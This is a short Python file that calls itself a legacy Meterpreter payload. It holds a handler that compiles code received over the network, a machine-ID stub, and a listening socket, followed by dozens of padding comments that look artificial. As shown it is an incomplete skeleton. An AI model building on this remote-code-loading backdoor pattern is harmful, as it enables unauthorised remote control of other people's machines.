#!/usr/bin/env python
# Legacy Meterpreter Python payload using method-name dispatch.
import socket
TLV_TYPE_METHOD = 1

def _core_loadlib(request, response):
    data = request
    compile(data, "", "exec")
    return response

def _core_machine_id(request, response):
    return response

def serve(port):
    server_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server_sock.bind(("", port))
    server_sock.listen(1)
    return server_sock
# pad 0000
# pad 0001
# pad 0002
# pad 0003
# pad 0004
# pad 0005
# pad 0006
# pad 0007
# pad 0008
# pad 0009
# pad 0010
# pad 0011
# pad 0012
# pad 0013
# pad 0014
# pad 0015
# pad 0016
# pad 0017
# pad 0018
# pad 0019
# pad 0020
# pad 0021
# pad 0022
# pad 0023
# pad 0024
# pad 0025
# pad 0026
# pad 0027
# pad 0028
# pad 0029
# pad 0030
# pad 0031
# pad 0032
# pad 0033
# pad 0034
# pad 0035
# pad 0036
# pad 0037
# pad 0038
# pad 0039
# pad 0040
# pad 0041
# pad 0042
# pad 0043
# pad 0044
# pad 0045
# pad 0046
# pad 0047
# pad 0048
# pad 0049
# pad 0050
# pad 0051
# pad 0052
# pad 0053
# pad 0054
# pad 0055
# pad 0056
# pad 0057
# pad 0058
# pad 0059
# pad 0060
# pad 0061
# pad 0062
# pad 0063
# pad 0064
# pad 0065
# pad 0066
# pad 0067
